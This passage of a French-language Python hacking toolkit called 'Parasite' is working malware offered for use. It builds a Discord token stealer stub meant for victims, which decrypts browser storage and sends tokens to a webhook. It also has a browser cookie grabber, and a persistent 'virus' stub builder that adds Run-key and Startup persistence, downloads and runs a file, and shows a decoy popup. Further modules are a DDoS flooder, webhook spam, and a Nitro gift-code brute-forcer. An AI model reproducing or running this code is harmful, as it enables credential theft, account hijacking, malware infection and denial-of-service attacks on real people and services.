            o[4*c+r] = s[4*((c+r) % 4)+r]
    return o

def _mix(s):
    o = [0]*16
    for c in range(4):
        a = [s[4*c+i] for i in range(4)]
        o[4*c+0] = _mul(a[0],2) ^ _mul(a[1],3) ^ a[2] ^ a[3]
        o[4*c+1] = a[0] ^ _mul(a[1],2) ^ _mul(a[2],3) ^ a[3]
        o[4*c+2] = a[0] ^ a[1] ^ _mul(a[2],2) ^ _mul(a[3],3)
        o[4*c+3] = _mul(a[0],3) ^ a[1] ^ a[2] ^ _mul(a[3],2)
    return o

def _enc(block, rk):
    s = [block[i] ^ rk[i] for i in range(16)]
    for r in range(1, 14):
        s = [_S[b] for b in s]
        s = _shift(s); s = _mix(s)
        s = [s[i] ^ rk[16*r+i] for i in range(16)]
    s = [_S[b] for b in s]
    s = _shift(s)
    return [s[i] ^ rk[224+i] for i in range(16)]

def _gmul(x, y):
    z = 0; v = y
    for i in range(127, -1, -1):
        if (x >> i) & 1: z ^= v
        v = (v >> 1) ^ 0xe1000000000000000000000000000000 if v & 1 else v >> 1
    return z

def _ghash(h, data):
    y = 0
    for i in range(0, len(data), 16):
        y ^= int.from_bytes(data[i:i+16].ljust(16, b"\0"), "big")
        y = _gmul(y, h)
    return y.to_bytes(16, "big")

def gcm_dec(key, iv, ct, tag):
    rk = _expand(key)
    h = int.from_bytes(bytes(_enc(b"\0"*16, rk)), "big")
    j0 = iv + b"\0\0\0\1"
    out = b""
    ctr = int.from_bytes(j0, "big")
    for i in range(0, len(ct), 16):
        ctr = (ctr + 1) & ((1 << 128) - 1)
        ks = bytes(_enc(ctr.to_bytes(16, "big"), rk))
        out += bytes(a ^ b for a, b in zip(ct[i:i+16], ks))
    lens = (0).to_bytes(8, "big") + (len(ct)*8).to_bytes(8, "big")
    s = _ghash(h, ct + b"\0" * ((-len(ct)) % 16) + lens)
    ek = bytes(_enc(j0, rk))
    calc = bytes(a ^ b for a, b in zip(s, ek))
    if calc != tag:
        dbg("tag gcm different (dechiffrement douteux)")
    return out

def dpapi(data):
    class B(ctypes.Structure):
        _fields_ = [("n", ctypes.c_ulong), ("p", ctypes.POINTER(ctypes.c_char))]
    buf = ctypes.create_string_buffer(data, len(data))
    i = B(len(data), ctypes.cast(buf, ctypes.POINTER(ctypes.c_char)))
    o = B()
    if not ctypes.windll.crypt32.CryptUnprotectData(
            ctypes.byref(i), None, None, None, None, 0, ctypes.byref(o)):
        return None
    try:
        return ctypes.string_at(o.p, o.n)
    finally:
        ctypes.windll.kernel32.LocalFree(o.p)

def master(base):
    try:
        raw = base64.b64decode(
            json.load(open(os.path.join(base, "Local State"), encoding="utf-8"))
            ["os_crypt"]["encrypted_key"])
        key = dpapi(raw[5:])
        return key if key and len(key) == 32 else None
    except Exception:
        return None

def leveldb(base):
    out = []
    for c in [base] + [os.path.join(base, d) for d in os.listdir(base)]:
        p = os.path.join(c, "Local Storage", "leveldb")
        if os.path.isdir(p):
            out.append(p)
    return out

def harvest():
    res = {}
    for name, raw in TARGETS:
        base = os.path.expandvars(raw)
        if not os.path.isdir(base):
            continue
        key = master(base)
        try:
            dirs = leveldb(base)
        except Exception:
            continue
        if not key:
            dbg("%s : cle absente (chiffre ou profil vide)" % name)
        n0 = len(res)
        for d in dirs:
            try:
                files = os.listdir(d)
            except Exception:
                continue
            for f in files:
                if not f.endswith((".ldb", ".log")):
                    continue
                try:
                    data = open(os.path.join(d, f), "rb").read().decode("latin-1")
                except Exception:
                    continue
                if key:
                    for e in ENCRE.findall(data):
                        try:
                            b = base64.b64decode(e[12:])
                            t = gcm_dec(key, b[:12], b[12:-16], b[-16:]).decode("utf-8", "replace")
                            if t: res[t] = name
                        except Exception:
                            pass
                for t in TOKRE.findall(data):
                    res.setdefault(t, name)
        dbg("%s : %d" % (name, len(res) - n0))
    for ff in glob.glob(os.path.expandvars(r"%APPDATA%\Mozilla\Firefox\Profiles\*\webappsstore.sqlite")):
        try:
            data = open(ff, "rb").read().decode("latin-1")
        except Exception:
            continue
        for t in TOKRE.findall(data):
            res.setdefault(t, "Firefox")
    return res

def check(tok):
    try:
        req = urllib.request.Request("https://discord.com/api/v9/users/@me",
                                     headers={"Authorization": tok, "User-Agent": UA})
        with urllib.request.urlopen(req, timeout=15) as r:
            return json.loads(r.read().decode())
    except urllib.error.HTTPError as e:
        dbg("check http %s" % e.code)
        return None
    except Exception as e:
        dbg("check err %s" % type(e).__name__)
        return None

def send(payload, tries=4):
    url = HOOK + ("&" if "?" in HOOK else "?") + "wait=true"
    body = json.dumps(payload).encode()
    for i in range(tries):
        try:
            req = urllib.request.Request(url, body, {
                "Content-Type": "application/json", "User-Agent": UA})
            with urllib.request.urlopen(req, timeout=20) as r:
                dbg("webhook ok (%s)" % r.status)
                return True
        except urllib.error.HTTPError as e:
            txt = e.read()[:300].decode("utf-8", "replace")
            dbg("webhook http %s : %s" % (e.code, txt))
            if e.code == 429 or e.code >= 500:
                time.sleep(2 * (i + 1)); continue
            return False
        except Exception as e:
            dbg("webhook err %s: %s" % (type(e).__name__, e))
            time.sleep(2 * (i + 1))
    return False

def main():
    dbg("demarrage | hook=%s" % HOOK[:70])
    if "discord" not in HOOK or "/webhooks/" not in HOOK:
        dbg("webhook invalide")
        return
    try: user = getpass.getuser()
    except Exception: user = "?"
    found = harvest()
    dbg("%d token(s) brut(s)" % len(found))

    valid = {}
    for t, src in found.items():
        d = check(t)
        if d: valid[t] = d
    dbg("%d token(s) valide(s)" % len(valid))

    if found:
        try:
            with open(DUMP, "a", encoding="utf-8") as f:
                for t, src in found.items():
                    f.write("%s|%s\n" % (src, t))
            dbg("dump local : %s" % DUMP)
        except Exception as e:
            dbg("dump echec %s" % e)

    send({"username": "Parasite | " + LABEL, "embeds": [{
        "title": "Nouvelle victime",
        "color": 0x7C5CFF,
        "fields": [
            {"name": "Machine", "value": "`%s`" % socket.gethostname(), "inline": True},
            {"name": "Utilisateur", "value": "`%s`" % user, "inline": True},
            {"name": "OS", "value": "`%s`" % platform.platform(), "inline": True},
            {"name": "Tokens", "value": "`%d valide(s) / %d brut(s)`" % (len(valid), len(found))},
        ]}]})

    items = [(src, t, valid.get(t)) for t, src in found.items()]
    sent = 0
    for i in range(0, len(items), 5):
        fields = []
        for src, t, d in items[i:i+5]:
            if d:
                fields.append({"name": src,
                               "value": "`%s` (%s)\n`%s`" % (d.get("username"), d.get("id"), t)})
            else:
                fields.append({"name": src, "value": "`%s` (non valide)" % t})
        if send({"username": "Parasite | " + LABEL,
                 "embeds": [{"title": "Tokens", "color": 0x7C5CFF, "fields": fields}]}):
            sent += 1
    dbg("termine | %d/%d lot(s) envoye(s)" % (sent, (len(items) + 4) // 5))

if __name__ == "__main__":
    try:
        if os.name == "nt":
            main()
    except Exception:
        dbg("crash :\n" + __import__("traceback").format_exc())
'''

def token_stub_builder():
    clear(); banner(CFG)
    info("genere un .py autonome a envoyer a la victime")
    out("aucune dependance : dpapi via ctypes + aes-gcm en pur python")
    out("cibles : discord, ptb, canary, dev, navigateurs (token web)")
    print()
    hook = pick_hook()
    if not hook:
        warn("sans webhook rien ne sera recu")
    if "/webhooks/" not in hook:
        warn("ce lien ne ressemble pas a un webhook discord")
    label = ask("nom de campagne", "discord")
    name  = ask("nom du fichier", "discord_update")
    name  = re.sub(r"[^\w.-]", "_", name) or "discord_update"

    code = STUB_TOK.replace("__HOOK__", hook).replace("__LABEL__", label)
    path = os.path.join(BASE, f"{name}.py")
    open(path, "w", encoding="utf-8").write(code)
    ok(f"fichier ecrit : {os.path.basename(path)}")

    if confirm("tester maintenant sur cette machine", "o"):
        info("execution du stub...\n")
        try:
            r = subprocess.run([sys.executable, path], capture_output=True,
                               encoding="utf-8", errors="replace", timeout=180)
            for line in (r.stdout or "").strip().splitlines():
                print("  " + line)
            if r.returncode != 0:
                err(f"code retour {r.returncode}")
                for line in (r.stderr or "").strip().splitlines()[-6:]:
                    print("  " + line)
        except Exception as e:
            err(str(e))
        logp = os.path.join(BASE, "parasite_debug.log")
        if os.path.isfile(logp):
            print()
            info("journal du stub :")
            for line in open(logp, encoding="utf-8").read().strip().splitlines()[-18:]:
                out(line)
        if confirm("ouvrir le dossier courant", "n"):
            try:
                if os.name == "nt": os.startfile(BASE)
            except Exception: pass

    if confirm("copier le chemin dans le presse-papiers", "o"):
        ok("copie") if clip(path) else warn("presse-papiers indisponible")
    if confirm("compiler en .exe (pyinstaller)", "n"):
        if ensure("PyInstaller"):
            try:
                subprocess.run(
                    f'pyinstaller --onefile --noconsole --clean --name "{name}" "{path}"',
                    shell=True, check=True)
                ok(f"binaire pret : dist/{name}.exe")
            except Exception as e:
                err(f"echec : {e}")
    pause()

def token_grabber():
    clear(); banner(CFG)
    box("Token Grabber", [
        f"{WHT}1{R} grab local          {DIM}cette machine{R}",
        f"{WHT}2{R} generer un .py       {DIM}pour une victime, zero dependance{R}",
        f"{WHT}0{R} retour",
    ])
    c = ask("choix", "1")
    if c == "0":
        return
    if c == "2":
        return token_stub_builder()
    return grab_local()

# ------------------------------------------------------------
#  COOKIE GRABBER
# ------------------------------------------------------------
def decrypt_cookie(key, blob):
    if blob[:3] in (b"v10", b"v11") and key:
        from cryptography.hazmat.primitives.ciphers.aead import AESGCM
        iv, ct, tag = blob[3:15], blob[15:-16], blob[-16:]
        return AESGCM(key).decrypt(iv, ct + tag, None).decode("utf-8", "replace")
    if blob[:3] == b"v20":
        return "[v20 app-bound]"
    try:
        return _dpapi(blob).decode("utf-8", "replace")
    except Exception:
        return "[indechiffrable]"

def harvest_cookies():
    rows = []
    crypto = need_crypto(verbose=False)
    for name, raw in TARGETS.items():
        base = os.path.expandvars(raw)
        if not os.path.isdir(base):
            continue
        key = _master_key(base) if crypto else None
        for pd in profile_dirs(base):
            db = os.path.join(pd, "Network", "Cookies")
            if not os.path.isfile(db):
                continue
            tmp = os.path.join(tempfile.gettempdir(), f"p_{uuid.uuid4().hex}.db")
            try:
                shutil.copy2(db, tmp)
                con = sqlite3.connect(tmp)
                for host, cname, val, enc in con.execute(
                        "SELECT host_key, name, value, encrypted_value FROM cookies"):
                    if not val and enc:
                        val = decrypt_cookie(key, enc)
                    if val and not val.startswith("["):
                        rows.append((name, host, cname, val))
                con.close()
            except Exception:
                pass
            finally:
                try: os.remove(tmp)
                except Exception: pass
    for ff in glob.glob(os.path.expandvars(r"%APPDATA%\Mozilla\Firefox\Profiles\*\cookies.sqlite")):
        try:
            con = sqlite3.connect(f"file:{ff}?mode=ro", uri=True)
            for host, cname, val in con.execute("SELECT host, name, value FROM moz_cookies"):
                if val:
                    rows.append(("Firefox", host, cname, val))
            con.close()
        except Exception:
            pass
    return rows

def cookie_grabber():
    clear(); banner(CFG)
    need_crypto()
    info("lecture des cookies navigateurs...\n")
    rows = harvest_cookies()
    if not rows:
        warn("aucun cookie lisible")
        return pause()
    for name, host, cname, val in rows[:40]:
        print(f"  {CYA}{name:<14}{R} {host[:32]:<32} {cname[:22]:<22} {DIM}{val[:26]}{R}")
    if len(rows) > 40:
        out(f"... et {len(rows) - 40} autres")
    ok(f"{len(rows)} cookie(s)")
    log("cookies", {"cookies": [{"src": n, "host": h, "name": c, "value": v} for n, h, c, v in rows]})
    if confirm("sauvegarder dans cookies.txt", "o"):
        with open(os.path.join(BASE, "cookies.txt"), "w", encoding="utf-8") as f:
            for r in rows:
                f.write("\t".join(r) + "\n")
        ok("cookies.txt ecrit")
    pause()

# ------------------------------------------------------------
#  GRAB COMPLET
# ------------------------------------------------------------
def sysinfo():
    try:
        user = getpass.getuser()
    except Exception:
        try: user = os.getlogin()
        except Exception: user = "?"
    try:
        return {
            "machine": socket.gethostname(), "user": user,
            "os": platform.platform(), "arch": platform.machine(),
            "cpu": platform.processor() or "?", "cores": os.cpu_count(),
        }
    except Exception:
        return {}

def public_ip():
    if not need_requests():
        return "?"
    for u in ("https://api.ipify.org", "https://ifconfig.me/ip", "https://icanhazip.com"):
        try:
            return requests.get(u, timeout=8, headers={"User-Agent": UA}).text.strip()
        except Exception:
            continue
    return "?"

def full_grab():
    clear(); banner(CFG)
    hook = pick_hook()
    if not hook:
        warn("sans webhook l'envoi ne partira pas")
    crypto = need_crypto()
    info("collecte...\n")

    si = sysinfo()
    ip = public_ip()
    tokens = harvest_tokens()
    cookies = harvest_cookies() if crypto else []

    ok(f"tokens : {len(tokens)}   cookies : {len(cookies)}   ip : {ip}")
    log("full", {"sys": si, "ip": ip, "tokens": list(tokens), "cookies": len(cookies)})

    fields = [{"name": k.capitalize(), "value": f"`{v}`", "inline": True} for k, v in si.items()]
    fields.append({"name": "IP publique", "value": f"`{ip}`", "inline": True})
    if hook:
        send_webhook(hook, username="Parasite | Full", embeds=[{
            "title": f"Profil complet - {si.get('machine','?')}",
            "color": CFG.get("color"), "fields": fields,
            "footer": {"text": datetime.now().strftime("%d/%m/%Y %H:%M:%S")}
        }])
        if tokens:
            body = "\n".join(f"{s} | {t}" for t, s in list(tokens.items())[:20])
            send_webhook(hook, username="Parasite | Full", content=f"**Tokens**\n```{body}```")
        ok("profil envoye")
    pause()

# ------------------------------------------------------------
#  BUILDER (stub persistant)
# ------------------------------------------------------------
STUB = r'''import os, sys, json, time, random, shutil, platform, socket, urllib.request, winreg, ctypes

WEBHOOK = "__HOOK__"; NAME = "__NAME__"; URL = "__URL__"
PERSIST = __PERSIST__; STARTUP = __STARTUP__; POPUP = __POPUP__
DELAY = __DELAY__; MUTEX = __MUTEX__

def appdata():
    return os.path.join(os.environ["APPDATA"], NAME)

def install():
    d = appdata(); os.makedirs(d, exist_ok=True)
    dst = os.path.join(d, NAME + ".exe")
    if not os.path.exists(dst):
        try: shutil.copy2(sys.executable, dst)
        except Exception: return None
    return dst

def persist(dst):
    if not dst: return
    if PERSIST:
        try:
            k = winreg.OpenKey(winreg.HKEY_CURRENT_USER,
                r"Software\Microsoft\Windows\CurrentVersion\Run", 0, winreg.KEY_SET_VALUE)
            winreg.SetValueEx(k, NAME, 0, winreg.REG_SZ, dst); winreg.CloseKey(k)
        except Exception: pass
    if STARTUP:
        try:
            s = os.path.join(os.environ["APPDATA"],
                r"Microsoft\Windows\Start Menu\Programs\Startup")
            shutil.copy2(dst, os.path.join(s, NAME + ".exe"))
        except Exception: pass

def once():
    if not MUTEX: return True
    try:
        ctypes.windll.kernel32.CreateMutexW(None, False, "Global\\" + NAME)
        return ctypes.windll.kernel32.GetLastError() != 183
    except Exception: return True

def notify():
    if not WEBHOOK: return
    data = json.dumps({"username": NAME, "embeds": [{"title": "Nouvelle infection",
        "color": 0x7C5CFF, "fields": [
            {"name": "Machine", "value": f"`{socket.gethostname()}`", "inline": True},
            {"name": "Utilisateur", "value": f"`{os.getlogin()}`", "inline": True},
            {"name": "OS", "value": f"`{platform.platform()}`"}]}]}).encode()
    try:
        urllib.request.urlopen(urllib.request.Request(WEBHOOK, data,
            {"Content-Type": "application/json"}), timeout=10)
    except Exception: pass

def download():
    if not URL: return
    p = os.path.join(os.environ["TEMP"], os.path.basename(URL))
    try:
        urllib.request.urlretrieve(URL, p); os.startfile(p)
    except Exception: pass

if __name__ == "__main__":
    try:
        if not once(): sys.exit(0)
        if DELAY: time.sleep(random.randint(3, DELAY))
        dst = install(); persist(dst); notify(); download()
        if POPUP: ctypes.windll.user32.MessageBoxW(0, "Une erreur est survenue.", "Systeme", 0x40)
    except Exception: pass
'''

def virus_builder():
    clear(); banner(CFG)
    info("genere un stub autonome, a compiler en .exe\n")
    name    = ask("nom du binaire", "Parasite")
    hook    = pick_hook()
    url     = ask("fichier a telecharger puis executer (vide = aucun)")
    reg     = confirm("persistance registre Run", "o")
    startup = confirm("persistance dossier Demarrage", "o")
    popup   = confirm("popup leurre", "o")
    mutex   = confirm("verrou anti-double execution", "o")
    delay   = ask_int("delai aleatoire max en secondes (0 = aucun)", 0, 0, 3600)

    code = (STUB.replace("__HOOK__", hook).replace("__NAME__", name).replace("__URL__", url)
                .replace("__PERSIST__", str(reg)).replace("__STARTUP__", str(startup))
                .replace("__POPUP__", str(popup)).replace("__MUTEX__", str(mutex))
                .replace("__DELAY__", str(delay)))
    path = os.path.join(BASE, f"{name}_stub.py")
    open(path, "w", encoding="utf-8").write(code)
    ok(f"stub ecrit : {os.path.basename(path)}")

    if not _have("PyInstaller"):
        warn("pyinstaller absent (le stub reste utilisable tel quel)")
        ensure("PyInstaller")

    admin = "--uac-admin " if confirm("exiger les droits admin", "n") else ""
    cmd = f'pyinstaller --onefile --noconsole {admin}--name "{name}" --clean "{path}"'
    info("commande de compilation :"); out(cmd)
    if confirm("compiler maintenant", "n"):
        try:
            subprocess.run(cmd, shell=True, check=True)
            ok(f"binaire pret : dist/{name}.exe")
        except Exception as e:
            err(f"echec : {e}")
    pause()

# ------------------------------------------------------------
#  DDOS
# ------------------------------------------------------------
def ddos():
    clear(); banner(CFG)
    box("Mode", [f"{WHT}1{R} UDP   {WHT}2{R} TCP connect   {WHT}3{R} HTTP   {WHT}4{R} auto (rotation)"])
    mode = ask("mode", "1")
    target = ask("cible (ip ou domaine)")
    try:
        ip = socket.gethostbyname(target)
    except Exception:
        err("resolution impossible"); return pause()
    port = ask_int("port", 80 if mode in ("3", "4") else 443, 1, 65535)
    threads_n = ask_int("threads", CFG.get("threads"), 1, 2000)
    def_dur = min(max(int(CFG.get("duration") or 1000), 1), 1000)
    duration = ask_int("duree en secondes (max 1000)", def_dur, 1, 1000)
    CFG.set("threads", threads_n); CFG.set("duration", duration)

    stop = time.time() + duration
    sent = [0]; lock = threading.Lock(); cur = [mode]

    def bump():
        with lock:
            sent[0] += 1

    def udp():
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        p = os.urandom(1024)
        while time.time() < stop:
            try: s.sendto(p, (ip, port)); bump()
            except Exception: pass

    def tcp():
        while time.time() < stop:
            try:
                s = socket.socket(); s.settimeout(3)
                s.connect((ip, port)); bump(); s.close()
            except Exception: pass

    def http():
        import urllib.request
        u = f"http://{ip}:{port}/"
        while time.time() < stop:
            try: urllib.request.urlopen(u, timeout=3).read(64); bump()
            except Exception: pass

    def worker():
        while time.time() < stop:
            {"1": udp, "2": tcp, "3": http}.get(cur[0], udp)()

    ok(f"cible {ip}:{port} - {threads_n} threads - {duration}s")
    pool = [threading.Thread(target=worker, daemon=True) for _ in range(threads_n)]
    [t.start() for t in pool]

    last = 0
    while time.time() < stop:
        time.sleep(1)
        if mode == "4" and int(time.time()) % 5 == 0:
            cur[0] = random.choice("123")
        pps = sent[0] - last; last = sent[0]
        print(f"\r  paquets {sent[0]:>10} | {pps:>6}/s | reste {int(stop - time.time()):>4}s | {cur[0]}  ", end="")
    print()
    ok(f"termine - {sent[0]} paquets ({sent[0] / duration:.0f}/s)")
    log("ddos", {"target": ip, "port": port, "mode": mode, "sent": sent[0], "duration": duration})
    pause()

# ------------------------------------------------------------
#  WEBHOOK TOOLKIT
# ------------------------------------------------------------
def webhook_tool():
    if not need_requests():
        return pause()
    while True:
        clear(); banner(CFG)
        box("Webhook", [f"{WHT}1{R} infos   {WHT}2{R} renommer   {WHT}3{R} spam",
                        f"{WHT}4{R} supprimer   {WHT}5{R} tester   {WHT}6{R} verifier une liste   {WHT}0{R} retour"])
        c = ask("choix")
        if c == "0":
            return
        if c == "6":
            try:
                urls = [l.strip() for l in open("webhooks.txt") if l.strip()]
            except FileNotFoundError:
                err("webhooks.txt introuvable"); pause(); continue
            for u in urls:
                alive = valid_webhook(u)
                (ok if alive else err)(f"{u[:60]}  {'vivant' if alive else 'mort'}")
            pause()
            continue

        url = ask("url du webhook", CFG.get("webhook"))
        if not valid_webhook(url):
            err("webhook invalide"); pause(); continue
        CFG.set("webhook", url)

        if c == "1":
            d = requests.get(url, timeout=10).json()
            for k in ("name", "id", "channel_id", "guild_id", "type"):
                print(f"  {CYA}{k:<11}{R} {d.get(k)}")
            pause()
        elif c == "2":
            n = ask("nouveau nom", "Parasite")
            r = requests.patch(url, json={"name": n}, timeout=10)
            ok("renomme") if r.status_code == 200 else err(f"http {r.status_code}")
            pause()
        elif c == "3":
            msg = ask("message", "parasite")
            n = ask_int("nombre", 10, 1, 500)
            delay = float(ask("delai (s)", "0.5") or 0.5)
            for i in range(n):
                send_webhook(url, content=f"{msg} [{i+1}/{n}]")
                print(f"\r  {i+1}/{n}", end=""); time.sleep(delay)
            print(); ok("spam termine"); pause()
        elif c == "4":
            r = requests.delete(url, timeout=10)
            ok("supprime") if r.status_code == 204 else err(f"http {r.status_code}")
            pause()
        elif c == "5":
            ok("envoye") if send_webhook(url, content="**Parasite** est connecte.") else err("echec")
            pause()

# ------------------------------------------------------------
#  NITRO / TOKEN (core)
# ------------------------------------------------------------
def nitro_check(code):
    if not need_requests():
        return "no-requests"
    code = code.split("/")[-1].split("?")[0].strip()
    try:
        r = requests.get(f"https://discord.com/api/v9/entitlements/gift-codes/{code}"
                         "?with_application=false&with_subscription_plan=true",
                         timeout=10, headers={"User-Agent": "Mozilla/5.0"})
        if r.status_code == 429: return "rate-limit"
        if r.status_code == 404: return "invalide"
        if r.status_code != 200:  return f"http {r.status_code}"
        d = r.json()
        if d.get("uses", 0) >= d.get("max_uses", 1): return "epuise"
        return f"VALIDE ({d.get('subscription_plan', {}).get('name','?')})"
    except Exception as e:
        return type(e).__name__

def nitro_tool():
    if not need_requests():
        return pause()
    while True:
        clear(); banner(CFG)
        box("Nitro", [f"{WHT}1{R} verifier un code   {WHT}2{R} verifier codes.txt   {WHT}3{R} generer   {WHT}0{R} retour"])
        c = ask("choix")
        if c == "0":
            return
        if c == "1":
            print(f"  -> {nitro_check(ask('code ou lien'))}"); pause()
        elif c == "2":
            try:
                codes = [l.strip() for l in open("codes.txt") if l.strip()]
            except FileNotFoundError:
                err("codes.txt introuvable"); pause(); continue
            for code in codes:
                res = nitro_check(code)
                (ok if "VALIDE" in res else err)(f"{code[:24]:<26} {res}")
                time.sleep(1.2)
            pause()
        elif c == "3":
            n = ask_int("nombre", 10, 1, 200); al = string.ascii_letters + string.digits
            for _ in range(n):
                code = "".join(random.choice(al) for _ in range(16))
                res = nitro_check(code)
                (ok if "VALIDE" in res else err)(f"{code}  {res}")
                time.sleep(1.2)
            pause()

def token_tool():
    if not need_requests():
        return pause()
    while True:
        clear(); banner(CFG)
        box("Token", [f"{WHT}1{R} infos d'un token   {WHT}2{R} verifier tokens.txt   {WHT}3{R} decoder le format   {WHT}0{R} retour"])
        c = ask("choix")
        if c == "0":
            return
        if c == "1":
            d, st = token_info(ask("token"))
            if not d:
                err(st)
            else:
                for k in ("username", "global_name", "id", "email", "phone",
                          "verified", "mfa_enabled", "premium_type"):
                    if k in d:
                        print(f"  {CYA}{k:<13}{R} {d[k]}")
                ok("token valide")
            pause()
        elif c == "2":
            try:
                toks = [l.strip().split("|")[-1] for l in open("tokens.txt") if l.strip()]
            except FileNotFoundError:
                err("tokens.txt introuvable"); pause(); continue
            for t in toks:
                d, st = token_info(t)
                (ok if d else err)(f"{t[:30]}...  {d['username'] if d else st}")
                time.sleep(1.2)
            pause()
        elif c == "3":
            p = ask("token").split(".")
            if len(p) != 3:
                warn("format non standard (attendu x.y.z)")
            else:
                try:
                    ok(f"user id probable : {base64.b64decode(p[0] + '==').decode()}")
                except Exception:
                    warn("premier segment non decodable")
            pause()

# ------------------------------------------------------------
#  RECON (core)
# ------------------------------------------------------------
def recon():
    if not need_requests():
        return pause()
    while True:
        clear(); banner(CFG)
        box("Recon", [f"{WHT}1{R} infos IP   {WHT}2{R} DNS   {WHT}3{R} scan de ports",
                      f"{WHT}4{R} mon IP publique   {WHT}5{R} infos invite Discord   {WHT}0{R} retour"])
        c = ask("choix")
        if c == "0":
            return
        if c == "1":
            ip = ask("ip")
            try:
                d = requests.get(f"http://ip-api.com/json/{ip}?fields=66842623", timeout=10).json()
                for k, v in d.items():
                    print(f"  {CYA}{k:<14}{R} {v}")
            except Exception as e:
                err(str(e))
            pause()
        elif c == "2":
            try:
                for *_, a in socket.getaddrinfo(ask("domaine"), None):
                    print(f"  {a[0]}")
            except Exception as e:
                err(str(e))
            pause()
        elif c == "3":
            try:
                ip = socket.gethostbyname(ask("hote"))
            except Exception:
                err("resolution impossible"); pause(); continue
            spec = ask("ports (22,80,443 ou 1-1024)", "1-1024")
            try:
                ports = range(*[int(x) for x in spec.split("-")]) if "-" in spec else \
                        [int(p) for p in spec.split(",")]
            except Exception:
                err("plage invalide"); pause(); continue
            opened = []
            def probe(p):
                s = socket.socket(); s.settimeout(0.6)
                if s.connect_ex((ip, p)) == 0:
                    opened.append(p); print(f"  {GRN}ouvert{R} {p}")
                s.close()
            ts = [threading.Thread(target=probe, args=(p,), daemon=True) for p in ports]
            [t.start() for t in ts]; [t.join() for t in ts]
            ok(f"{len(opened)} port(s) ouvert(s)")
            pause()
        elif c == "4":
            print(f"  {public_ip()}"); pause()
        elif c == "5":
            code = ask("code ou lien d'invite").split("/")[-1]
            try:
                d = requests.get(f"https://discord.com/api/v9/invites/{code}?with_counts=true",
                                 timeout=10, headers={"User-Agent": "Mozilla/5.0"}).json()
                if d.get("guild"):
                    g = d["guild"]
                    print(f"  {CYA}serveur{R} {g.get('name')} ({g.get('id')})")
                    print(f"  {CYA}membres{R} {d.get('approximate_member_count')}")
                    print(f"  {CYA}en ligne{R} {d.get('approximate_presence_count')}")
                    print(f"  {CYA}salon{R} #{d.get('channel', {}).get('name')}")
                else:
                    err("invite invalide ou expiree")
            except Exception as e:
                err(str(e))
            pause()

# ------------------------------------------------------------
#  UTILS / SETTINGS
# ------------------------------------------------------------
def utils():
    while True:
        clear(); banner(CFG)
        box("Utilitaires", [f"{WHT}1{R} b64 encode   {WHT}2{R} b64 decode   {WHT}3{R} mot de passe",
                            f"{WHT}4{R} hash   {WHT}5{R} uuid4   {WHT}6{R} horodatage   {WHT}0{R} retour"])
        c = ask("choix")
        if c == "0":
            return
        if c == "1":
            print("  " + base64.b64encode(ask("texte").encode()).decode()); pause()
        elif c == "2":
            try:
                print("  " + base64.b64decode(ask("b64") + "==").decode())
            except Exception as e:
                err(str(e))
            pause()
        elif c == "3":
            n = ask_int("longueur", 20, 4, 512)
            pool = string.ascii_letters + string.digits + "!@#$%^&*-_=+"
            print("  " + "".join(random.choice(pool) for _ in range(n))); pause()
        elif c == "4":
            t = ask("texte").encode()
            for a in ("md5", "sha1", "sha256"):
                print(f"  {CYA}{a:<7}{R} {hashlib.new(a, t).hexdigest()}")
            pause()
        elif c == "5":
            print("  " + str(uuid.uuid4())); pause()
        elif c == "6":
            try:
                v = int(ask("timestamp unix ou id discord"))
                if v > 10**12:
                    v //= 1000
                print("  " + datetime.fromtimestamp(v).strftime("%d/%m/%Y %H:%M:%S"))
            except Exception as e:
                err(str(e))
            pause()

def settings():
    clear(); banner(CFG)
    box("Configuration", [
        f"webhook      : {CFG.get('webhook') or DIM + 'non defini' + R}",
        f"port defaut  : {CFG.get('default_port')}",
        f"redirection  : {CFG.get('redirect') or DIM + 'aucune' + R}",
        f"threads      : {CFG.get('threads')}",
        f"duree ddos   : {CFG.get('duration')}s {DIM}(max 1000){R}",
        f"logs         : {LOG_DIR}",
        f"python       : {sys.executable}",
    ])
    print()
    print(f"  {WHT}1{R} changer le webhook   {WHT}2{R} changer le port   {WHT}3{R} changer la redirection")
    print(f"  {WHT}4{R} vider les logs       {WHT}5{R} reinitialiser      {WHT}6{R} reparer les dependances   {WHT}0{R} retour")
    c = ask("choix")
    if c == "1":
        h = ask("webhook")
        CFG.set("webhook", h); ok("enregistre") if valid_webhook(h) else warn("enregistre (non valide)")
    elif c == "2":
        CFG.set("default_port", ask_int("port", CFG.get("default_port"), 1, 65535)); ok("enregistre")
    elif c == "3":
        CFG.set("redirect", ask("url")); ok("enregistre")
    elif c == "4":
        n = 0
        for f in glob.glob(os.path.join(LOG_DIR, "*")):
            try: os.remove(f); n += 1
            except Exception: pass
        ok(f"{n} fichier(s) supprime(s)")
    elif c == "5":
        CFG.data = dict(DEFAULTS); CFG.set("webhook", ""); ok("reinitialise")
    elif c == "6":
        ensure("requests")
        ensure("flask", attr="Flask")
        need_crypto()
        ensure("PyInstaller")
        _FAILED_DEPS.clear()
        deps_line()
    if c != "0":
        pause()

# ============================================================
#  OSINT / RESEAU
# ============================================================
def tool_info():
    clear(); banner(CFG)
    box("Tool Info", [
        f"{CYA}nom{R}      Parasite",
        f"{CYA}version{R}  3.1",
        f"{CYA}modules{R}  41 (3 pages)",
        f"{CYA}langue{R}   python 3 / windows prioritaire",
        f"{CYA}stockage{R} config.json, logs/*.jsonl, tokens.txt, cookies.txt",
        f"{CYA}reseau{R}  ip-api, discord api, dns.google, gravatar",
        "",
        f"{DIM}core      ip / token / cookie / builder / ddos / webhook / nitro{R}",
        f"{DIM}osint     dox / username / email / numero / ip / sqli / scanner{R}",
        f"{DIM}discord   nuker / joiner / leaver / login / raid / spammer / report{R}",
        "",
        f"{YEL}les tokens restent sur la machine, seuls les envois volontaires{R}",
        f"{YEL}vers un webhook sortent du poste.{R}",
    ])
    print()
    print(f"  {WHT}1{R} ouvrir le dossier du tool   {WHT}2{R} afficher les dependances   {WHT}0{R} retour")
    c = ask("choix")
    if c == "1":
        try:
            if os.name == "nt": os.startfile(BASE)
            else: subprocess.run(["xdg-open", BASE], check=False)
            ok(BASE)
        except Exception as e:
            err(str(e))
        pause()
    elif c == "2":
        deps_line(); pause()

def tool_website():
    clear(); banner(CFG)
    box("Tool Website", [f"{CYA}site{R} {TOOL_SITE}",
                         f"{DIM}modifiable via la constante TOOL_SITE en haut du fichier{R}"])
    print()
    if confirm("ouvrir dans le navigateur", "o"):
        ok("ouverture") if open_url(TOOL_SITE) else err("navigateur indisponible")
    if confirm("copier l'url", "n"):
